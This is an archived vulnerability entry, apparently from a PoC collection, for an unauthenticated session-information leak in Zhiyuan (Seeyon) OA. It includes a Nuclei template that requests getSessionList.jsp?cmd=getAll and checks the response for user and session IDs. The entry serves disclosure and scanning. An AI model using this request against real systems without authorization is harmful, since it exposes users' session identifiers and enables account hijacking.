---
title: 'zhiyuan-oa-session-leak: Zhiyuan OA Session Leak'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Zhiyuan OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/zhiyuan-oa-session-leak.yaml
biupoc_url: https://poc.biu.life/ti/RPvUtWzBnYMPipqdBRNTy84uQaOG3f21a_JmeRA-uziHpp8KL7dB6u4m2oG2WkT_NoZYNzKc671JXIjb2Z0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/zhiyuan-oa-session-leak.yaml
- https://github.com/tr0uble-mAker/POC-bomber/issues/27
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.1.0
---

# zhiyuan-oa-session-leak: Zhiyuan OA Session Leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RPvUtWzBnYMPipqdBRNTy84uQaOG3f21a_JmeRA-uziHpp8KL7dB6u4m2oG2WkT_NoZYNzKc671JXIjb2Z0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Zhiyuan OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in Zhiyuan OA allows remote unauthenticated users access to sensitive session information via the 'getSessionList.jsp' endpoint.

## PoC

```yaml
id: zhiyuan-oa-session-leak

info:
  name: Zhiyuan OA Session Leak
  author: pikpikcu
  severity: medium
  description: A vulnerability in Zhiyuan OA allows remote unauthenticated users access to sensitive session information via the 'getSessionList.jsp' endpoint.
  reference:
    - https://www.zhihuifly.com/t/topic/3345
  metadata:
    max-request: 1
  tags: zhiyuan,leak,disclosure,seeyon,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/yyoa/ext/https/getSessionList.jsp?cmd=getAll"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<usrID>"
          - "<sessionID>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207f4e643a3c052bcbd818e290c534a35b9ce33fe5c8455f8579dba8e0a10ba8ba022100a2cfec17ab0cb30cd32fe3fbaf0b7eb2a04d92598ae4ebca668e90f88766af47:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zhiyuan-oa-session-leak-zhiyuan-oa-session-leak.yaml`](../../pocs/2025/2025_zhiyuan-oa-session-leak-zhiyuan-oa-session-leak.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/zhiyuan-oa-session-leak.yaml
- https://github.com/tr0uble-mAker/POC-bomber/issues/27
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.1.0
